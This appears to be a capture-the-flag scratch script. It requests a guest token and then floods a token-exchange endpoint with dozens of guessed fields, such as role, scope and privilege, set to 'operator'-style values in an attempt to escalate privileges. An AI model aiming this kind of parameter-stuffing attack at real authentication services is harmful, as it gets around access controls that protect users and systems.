#!/usr/bin/env python3
"""Heuristic all-field shotguns: token-ish -> valid guest token; others -> operator-ish value."""
import sys, json, re, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

EXTRA = ["guest_token","token","access_token","subject_token","operator_token","scope","role","typ",
         "type","channel","access","level","mode","grant_type","audience","aud","resource","target",
         "requested_type","requested_role","requested_token_type","token_type","as","to","want",
         "subject","actor","actor_token","identity","profile","tier","kind","class","capability",
         "permissions","privilege","user","username","account","destination","dest","upgrade","elevate",
         "guest","bearer","jwt","assertion","credential","code","ticket","key","secret","api_key"]

TOKENISH = re.compile(r"(tok|token|jwt|assert|cred|code|ticket|secret|bearer|auth|sig|pass|key)", re.I)

def main():
    cands = set(json.load(open('/home/thinh/ctf/bypassctf/scratch/73/exchange_field_cands.json')))
    cands.update(EXTRA)
    st, hd, b = gw.http_post_json("/api/session", {})
    tok = json.loads(b)["guest_token"]
    time.sleep(0.8)
    for tag, nonval in [("operator", "operator"), ("oa", "oa"), ("true", True), ("ops", "ops")]:
        body = {}
        for f in cands:
            body[f] = tok if TOKENISH.search(f) else nonval
        st, hd, b = gw.http_post_json("/api/token/exchange", body, timeout=30)
        print(tag, "n", len(body), "=>", st, b[:250], flush=True)
        time.sleep(1.0)

if __name__ == '__main__':
    main()
